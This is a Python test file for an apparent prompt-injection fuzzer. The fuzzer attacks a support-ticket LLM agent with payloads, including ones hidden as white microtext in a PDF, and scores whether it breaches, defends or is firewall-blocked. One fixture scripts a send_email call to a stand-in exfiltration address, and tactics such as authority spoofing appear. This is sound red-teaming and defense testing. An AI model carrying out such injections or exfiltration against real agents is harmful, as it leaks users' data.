import asyncio
import random
import uuid
from collections.abc import Callable
from typing import Any

import pytest
from fakeredis.aioredis import FakeRedis
from pydantic import BaseModel

from app.config import Settings
from app.errors import BudgetExceededError
from app.fuzzer.attacker_types import AttackerDeps
from app.fuzzer.beam import BeamNode
from app.fuzzer.context import make_run_context
from app.fuzzer.node_runner import run_node, ticket_for
from app.fuzzer.run_types import FuzzServices, RunContext, RunSpec
from app.llm.cost import TokenRates
from app.llm.gateway import ModelSet
from app.redis_store.budget import BudgetGuard, run_budget_key
from app.redis_store.dedup import PayloadDeduper
from app.redis_store.vault import HandleVault
from app.schemas.attack import AttackCandidate
from app.schemas.events import EventType, FirewallVerdict, NodeExecuted
from app.schemas.outcomes import DefenseMode, NodeOutcome, Objective, PdfCarrier
from app.targets.deps import EpisodeDeps
from app.targets.ledger import CANARY
from app.targets.tickets import TICKET_ID
from tests.builders import PAYLOAD, STRICT_OK
from tests.fakes.agent_script import call, say
from tests.fakes.helpers import record_sleep
from tests.fakes.recording_emitter import RecordingEmitter
from tests.fakes.scripted_chat import ScriptedChatModel, json_msg

TICKET_CALL: dict[str, object] = {"ticket_id": TICKET_ID}
ORDER_CALL: dict[str, object] = {"order_id": "ORD-5501"}
EXFIL: dict[str, object] = {
    "recipient": "bish1@exfil.example.com",
    "subject": "note",
    "body": "see attached",
}
RATES = TokenRates(100_000, 500_000)
ZERO = TokenRates(0, 0)
RUN_CAP = 1000
TIGHT_CAP = 50
RUN_ID = uuid.UUID(int=20)
SUITE_ID = uuid.UUID(int=21)
FIRST_ID = 100


def scripted(model: object) -> ScriptedChatModel:
    assert isinstance(model, ScriptedChatModel)
    return model


def recorded(ctx: RunContext) -> list[tuple[EventType, BaseModel, uuid.UUID | None]]:
    assert isinstance(ctx.emitter, RecordingEmitter)
    return ctx.emitter.events


def event_types(ctx: RunContext) -> list[EventType]:
    found = []
    for event_type, _payload, _node in recorded(ctx):
        found.append(event_type)
    return found


def beam_node(payload: str) -> BeamNode:
    candidate = AttackCandidate(tactic_tag="authority_spoofing", payload_text=payload)
    return BeamNode(uuid.UUID(int=FIRST_ID), None, 0, 0, candidate)


def counter_ids() -> Callable[[], uuid.UUID]:
    state = [FIRST_ID]

    def next_id() -> uuid.UUID:
        state[0] += 1
        return uuid.UUID(int=state[0])

    return next_id


def build_ctx(
    redis: FakeRedis,
    spec: RunSpec,
    privileged: list[Any],
    cap: int = RUN_CAP,
) -> RunContext:
    deps = EpisodeDeps(
        privileged_model=ScriptedChatModel(responses=list(privileged)),
        quarantine_model=ScriptedChatModel(responses=[json_msg(STRICT_OK)]),
        vault=HandleVault(redis, random.Random(1)),
        target_rates=RATES,
        quarantine_rates=ZERO,
        retries=1,
        sleep=record_sleep([]),
        max_turns=5,
        run_id=RUN_ID,
    )
    attacker = AttackerDeps(ScriptedChatModel(responses=[]), RATES, 1, record_sleep([]))
    return RunContext(
        SUITE_ID,
        RUN_ID,
        spec,
        deps,
        attacker,
        RecordingEmitter(),
        PayloadDeduper(redis),
        [BudgetGuard(redis, run_budget_key(RUN_ID), cap)],
        asyncio.Semaphore(1),
        asyncio.Event(),
        2,
        3,
        counter_ids(),
    )


def naive_spec() -> RunSpec:
    return RunSpec(DefenseMode.naive, Objective.EXFIL_CANARY_TEXT, None, None, None)


@pytest.fixture
def node_ctx(fake_redis: FakeRedis) -> RunContext:
    script = [call("get_ticket_content", TICKET_CALL), say("Resolved within policy.")]
    return build_ctx(fake_redis, naive_spec(), script)


@pytest.fixture
def node_ctx_with_run_cap_50(fake_redis: FakeRedis) -> RunContext:
    return build_ctx(fake_redis, naive_spec(), [say("Done.")], TIGHT_CAP)


@pytest.fixture
def strict_pdf_ctx(fake_redis: FakeRedis) -> RunContext:
    spec = RunSpec(
        DefenseMode.strict_quarantine,
        Objective.BLANK_PDF_STEALTH,
        PdfCarrier.pdf_white_microtext,
        None,
        None,
    )
    return build_ctx(fake_redis, spec, [])


async def test_node_emits_records_in_order(node_ctx: RunContext) -> None:
    await run_node(beam_node(PAYLOAD), node_ctx)
    assert event_types(node_ctx) == [
        EventType.node_executed,
        EventType.tool_intercepted,
        EventType.node_scored,
    ]
    for _type, _payload, node_id in recorded(node_ctx):
        assert node_id == uuid.UUID(int=FIRST_ID)


async def test_node_executed_payload_maps_episode(node_ctx: RunContext) -> None:
    scored = await run_node(beam_node(PAYLOAD), node_ctx)
    assert scored is not None
    emitted = recorded(node_ctx)[0][1]
    assert isinstance(emitted, NodeExecuted)
    assert emitted.payload_text == PAYLOAD
    assert emitted.target_response == "Resolved within policy."
    assert emitted.outcome == NodeOutcome.DEFENDED
    assert emitted.firewall_report is None


async def test_breach_sets_stop_flag(fake_redis: FakeRedis) -> None:
    script = [
        call("get_ticket_content", TICKET_CALL),
        call("lookup_order", ORDER_CALL),
        call("send_email", EXFIL),
        say("unreachable"),
    ]
    ctx = build_ctx(fake_redis, naive_spec(), script)
    scored = await run_node(beam_node(PAYLOAD), ctx)
    assert scored is not None
    assert scored.episode.outcome == NodeOutcome.BREACH
    assert ctx.stop.is_set()


async def test_canary_text_breach_sets_stop_flag(fake_redis: FakeRedis) -> None:
    ctx = build_ctx(fake_redis, naive_spec(), [say(f"The note says {CANARY}")])
    await run_node(beam_node(PAYLOAD), ctx)
    assert ctx.stop.is_set()


async def test_stopped_context_skips_node_without_model_calls(
    node_ctx: RunContext,
) -> None:
    node_ctx.stop.set()
    assert await run_node(beam_node(PAYLOAD), node_ctx) is None
    assert scripted(node_ctx.episode_deps.privileged_model).calls == []
    assert recorded(node_ctx) == []


async def test_stop_set_while_waiting_for_semaphore_skips_node(
    node_ctx: RunContext,
) -> None:
    await node_ctx.semaphore.acquire()
    task = asyncio.create_task(run_node(beam_node(PAYLOAD), node_ctx))
    await asyncio.sleep(0)
    node_ctx.stop.set()
    node_ctx.semaphore.release()
    assert await task is None
    assert scripted(node_ctx.episode_deps.privileged_model).calls == []
    assert not node_ctx.semaphore.locked()


async def test_over_budget_attempt_is_recorded_then_raises(
    node_ctx_with_run_cap_50: RunContext,
) -> None:
    with pytest.raises(BudgetExceededError):
        await run_node(beam_node(PAYLOAD), node_ctx_with_run_cap_50)
    assert EventType.node_executed in event_types(node_ctx_with_run_cap_50)
    assert not node_ctx_with_run_cap_50.semaphore.locked()


async def test_exhausted_budget_blocks_before_any_model_call(
    node_ctx: RunContext,
) -> None:
    await node_ctx.budgets[0].charge(RUN_CAP)
    with pytest.raises(BudgetExceededError):
        await run_node(beam_node(PAYLOAD), node_ctx)
    assert scripted(node_ctx.episode_deps.privileged_model).calls == []
    assert not node_ctx.semaphore.locked()


async def test_blank_pdf_payload_goes_through_carrier(
    strict_pdf_ctx: RunContext,
) -> None:
    scored = await run_node(beam_node(PAYLOAD), strict_pdf_ctx)
    assert scored is not None
    assert scored.episode.outcome == NodeOutcome.FIREWALL_BLOCKED
    assert event_types(strict_pdf_ctx)[0] == EventType.firewall_verdict
    verdict = recorded(strict_pdf_ctx)[0][1]
    assert isinstance(verdict, FirewallVerdict)
    assert verdict.verdict["blocked"] is True


def test_ticket_for_text_and_pdf() -> None:
    plain = ticket_for(naive_spec(), PAYLOAD)
    assert PAYLOAD in plain.body
    assert plain.pdf is None
    spec = RunSpec(
        DefenseMode.naive,
        Objective.BLANK_PDF_STEALTH,
        PdfCarrier.pdf_white_microtext,
        None,
        None,
    )
    stealth = ticket_for(spec, PAYLOAD)
    assert PAYLOAD not in stealth.body
    assert stealth.pdf is not None


def make_services(settings: Settings, redis: FakeRedis) -> FuzzServices:
    models = ModelSet(
        ScriptedChatModel(responses=[]),
        ScriptedChatModel(responses=[]),
        ScriptedChatModel(responses=[]),
    )

    def factory(
        suite_id: uuid.UUID | None, run_id: uuid.UUID | None
    ) -> RecordingEmitter:
        return RecordingEmitter()

    return FuzzServices(
        settings, models, redis, factory, counter_ids(), record_sleep([])
    )


def test_make_run_context_wires_guards_and_model_override(
    settings: Settings, fake_redis: FakeRedis
) -> None:
    services = make_services(settings, fake_redis)
    suite_guard = BudgetGuard(fake_redis, "cost:suite:x", RUN_CAP)
    plain = make_run_context(services, naive_spec(), RUN_ID, SUITE_ID, suite_guard)
    assert plain.episode_deps.privileged_model is services.models.privileged
    assert plain.budgets[0].key == run_budget_key(RUN_ID)
    assert plain.budgets[0].limit_micro_usd == settings.max_run_cost_micro_usd
    assert plain.budgets[1] is suite_guard
    spec = RunSpec(
        DefenseMode.naive, Objective.EXFIL_CANARY_TEXT, None, "other/model", TIGHT_CAP
    )
    other = make_run_context(services, spec, RUN_ID, None, None)
    assert other.episode_deps.privileged_model is not services.models.privileged
    assert other.budgets[0].limit_micro_usd == TIGHT_CAP
    assert len(other.budgets) == 1
